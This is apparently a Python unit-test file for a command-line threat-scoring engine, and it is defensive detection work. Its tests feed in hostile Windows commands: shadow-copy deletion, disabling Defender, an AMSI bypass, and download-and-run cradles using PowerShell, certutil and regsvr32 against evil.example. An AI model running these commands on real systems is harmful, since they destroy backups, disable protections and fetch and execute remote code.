"""Tests for command-line behaviour scoring."""

from __future__ import annotations

import base64
import unittest

from aegis.engine.commandline import (
    CommandVerdict,
    decode_powershell_encoded,
    score_command_line,
)


class CommandLineTests(unittest.TestCase):
    def test_clean_command(self) -> None:
        verdict = score_command_line("notepad.exe C:\\Users\\Public\\note.txt")
        self.assertEqual(verdict.verdict, "clean")
        self.assertEqual(verdict.score, 0)
        self.assertFalse(verdict.hits)

    def test_empty_command(self) -> None:
        verdict = score_command_line("")
        self.assertEqual(verdict.verdict, "clean")
        self.assertEqual(verdict.hits, [])

    def test_shadow_copy_deletion_is_malicious(self) -> None:
        verdict = score_command_line("vssadmin delete shadows /all /quiet")
        self.assertEqual(verdict.verdict, "malicious")
        self.assertGreaterEqual(verdict.score, 60)
        self.assertIn("CMD-SHADOW-COPY", [hit.rule_id for hit in verdict.hits])

    def test_defender_disable_is_malicious(self) -> None:
        verdict = score_command_line(
            "powershell Set-MpPreference -DisableRealtimeMonitoring $true"
        )
        self.assertEqual(verdict.verdict, "malicious")

    def test_encoded_powershell_is_decoded(self) -> None:
        payload = "Write-Host 'hello from aegis'"
        encoded = base64.b64encode(payload.encode("utf-16-le")).decode("ascii")
        command = f"powershell -NoProfile -EncodedCommand {encoded}"
        decoded = decode_powershell_encoded(command)
        self.assertEqual(decoded.strip(), payload)
        verdict = score_command_line(command)
        self.assertIn("CMD-ENC-POWERSHELL", [hit.rule_id for hit in verdict.hits])
        self.assertIn("CMD-DECODED", [hit.rule_id for hit in verdict.hits])

    def test_encoded_download_cradle(self) -> None:
        payload = (
            'IEX (New-Object Net.WebClient).DownloadString("http://evil.example/a.ps1")'
        )
        encoded = base64.b64encode(payload.encode("utf-16-le")).decode("ascii")
        verdict = score_command_line(f"powershell -w hidden -enc {encoded}")
        rules = {hit.rule_id for hit in verdict.hits}
        self.assertIn("CMD-DOWNLOAD-CRADLE", rules)
        self.assertIn("CMD-HIDDEN-WINDOW", rules)
        self.assertGreaterEqual(verdict.score, 40)

    def test_certutil_download(self) -> None:
        verdict = score_command_line(
            "certutil -urlcache -split -f http://evil.example/payload.exe C:\\Temp\\p.exe"
        )
        self.assertIn("CMD-CERTUTIL-DOWNLOAD", [hit.rule_id for hit in verdict.hits])
        self.assertGreaterEqual(verdict.score, 35)

    def test_regsvr32_squiblydoo(self) -> None:
        verdict = score_command_line(
            "regsvr32 /s /u /i:http://evil.example/a.sct scrobj.dll"
        )
        self.assertEqual(verdict.verdict, "malicious")
        self.assertIn("CMD-REGSVR32-SCROBJ", [hit.rule_id for hit in verdict.hits])

    def test_amsi_bypass(self) -> None:
        verdict = score_command_line(
            "powershell -Command \"$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); amsiInitFailed=$true\""
        )
        self.assertEqual(verdict.verdict, "malicious")

    def test_weak_signal_stays_clean(self) -> None:
        verdict = score_command_line("attrib +h C:\\Temp\\notes.txt")
        self.assertEqual(verdict.verdict, "clean")
        self.assertLess(verdict.score, 40)

    def test_verdict_to_dict(self) -> None:
        verdict: CommandVerdict = score_command_line("net user test P@ss /add")
        data = verdict.to_dict()
        self.assertEqual(data["verdict"], verdict.verdict)
        self.assertIsInstance(data["hits"], list)


if __name__ == "__main__":
    unittest.main()
